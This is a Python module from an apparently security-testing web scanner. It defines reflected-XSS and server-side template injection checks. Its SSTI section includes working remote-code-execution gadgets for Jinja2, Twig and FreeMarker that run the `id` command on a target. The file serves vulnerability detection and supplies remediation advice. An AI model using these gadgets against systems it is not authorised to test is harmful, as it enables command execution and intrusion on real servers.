"""Reflection-based checks: reflected XSS and SSTI."""

from __future__ import annotations

import html
import re

from ....context import Context
from ....findings import Finding
from ..base import Baseline, Check, CheckBudget, Target, build_url, timed_get

_CANARY = "orzr{}xq"


class XSSCheck(Check):
    id = "web-xss"
    name = "Reflected XSS"
    category = "xss"
    owasp = "A03:2021"
    cwe = 79
    source_skill = "testing-for-xss-vulnerabilities-with-burpsuite"
    payload_categories = ("xss",)
    parts = ("query", "body")

    _BREAKERS = ['"', "'", "<", ">", "(", ")", "{", "}", "`", "/"]

    def probe(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        import random
        canary = _CANARY.format(random.randint(1000, 9999))
        r, _ = timed_get(ctx, build_url(target, canary), budget)
        if r is None or canary not in r.text:
            return []
        # canary reflected - now see which context-breaking chars survive
        probe_val = canary + "".join(self._BREAKERS)
        r2, _ = timed_get(ctx, build_url(target, probe_val), budget)
        if r2 is None:
            return []
        body = r2.text
        raw_hit = probe_val in body
        survived = [c for c in self._BREAKERS if (canary + c) in body or f"{canary}{c}" in body]
        # crude context sniff
        idx = body.find(canary)
        ctx_hint = "unknown"
        if idx != -1:
            around = body[max(0, idx - 40):idx + 40]
            if re.search(r"<script[^>]*>[^<]*$", body[:idx]):
                ctx_hint = "script"
            elif re.search(r'=\s*["\'][^"\']*$', body[:idx]):
                ctx_hint = "attribute"
            elif "<" in around and ">" in around:
                ctx_hint = "html"

        if not raw_hit and not survived:
            return [self.finding(
                target, name="Reflected input (HTML-encoded)", severity="info",
                confidence="firm", payload=canary,
                evidence={"context": ctx_hint, "note": "value reflected but special chars encoded"},
            )]
        sev = "high" if ("<" in survived and ">" in survived) or ctx_hint == "script" else "medium"
        return [self.finding(
            target, name=f"Reflected XSS ({ctx_hint} context)", severity=sev,
            confidence="firm" if raw_hit else "tentative", payload=probe_val,
            evidence={"context": ctx_hint, "chars_unencoded": survived,
                      "reflection": html.escape(body[max(0, idx - 20):idx + 40]) if idx != -1 else ""},
            remediation="Contextually output-encode reflected input; add a strict CSP.",
        )]


class SSTICheck(Check):
    id = "web-ssti"
    name = "Server-Side Template Injection"
    category = "ssti"
    owasp = "A03:2021"
    cwe = 1336
    source_skill = "exploiting-template-injection-vulnerabilities"
    payload_categories = ("ssti",)
    parts = ("query", "body")

    # payload -> the string that proves evaluation
    _MARKERS = [("{{7*7}}", "49"), ("${7*7}", "49"), ("#{7*7}", "49"),
                ("<%= 7*7 %>", "49"), ("{7*7}", "49"), ("{{7*'7'}}", "7777777")]

    def probe(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        base = Baseline().get(ctx, target, budget)
        for payload, expect in self._MARKERS:
            if budget.exhausted:
                break
            r, _ = timed_get(ctx, build_url(target, payload), budget)
            if r is None:
                continue
            # avoid false positive: the literal payload must be gone and the result present
            if expect in r.text and payload not in r.text and (not base or expect not in base["sample"]):
                engine = "jinja2" if expect == "7777777" else "generic"
                return [self.finding(
                    target, name=f"SSTI — {payload} evaluated to {expect}", severity="high",
                    confidence="firm", payload=payload,
                    evidence={"marker": payload, "result": expect, "engine_hint": engine},
                    remediation="Do not pass user input into template source; use a sandboxed renderer.",
                )]
        return []

    _RCE_GADGETS = [
        ("jinja2", "{{cycler.__init__.__globals__.os.popen('id').read()}}", "uid="),
        ("jinja2", "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}", "uid="),
        ("twig", "{{['id']|filter('system')}}", "uid="),
        ("freemarker", '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', "uid="),
    ]

    def exploit(self, target: Target, ctx: Context, budget: CheckBudget) -> list[Finding]:
        """--ssti-rce: engine-specific command-execution gadgets (runs `id`)."""
        for engine, gadget, marker in self._RCE_GADGETS:
            if budget.exhausted:
                break
            r, _ = timed_get(ctx, build_url(target, gadget), budget)
            if r is not None and marker in r.text:
                return [self.finding(
                    target, name=f"SSTI — remote code execution ({engine})", severity="critical",
                    confidence="confirmed", payload=gadget,
                    evidence={"command": "id", "output_excerpt": _grab(r.text, marker)},
                    remediation="Never render user-controlled template source.",
                )]
        return []


def _grab(text: str, marker: str) -> str:
    i = text.find(marker)
    return text[i:i + 120] if i != -1 else ""
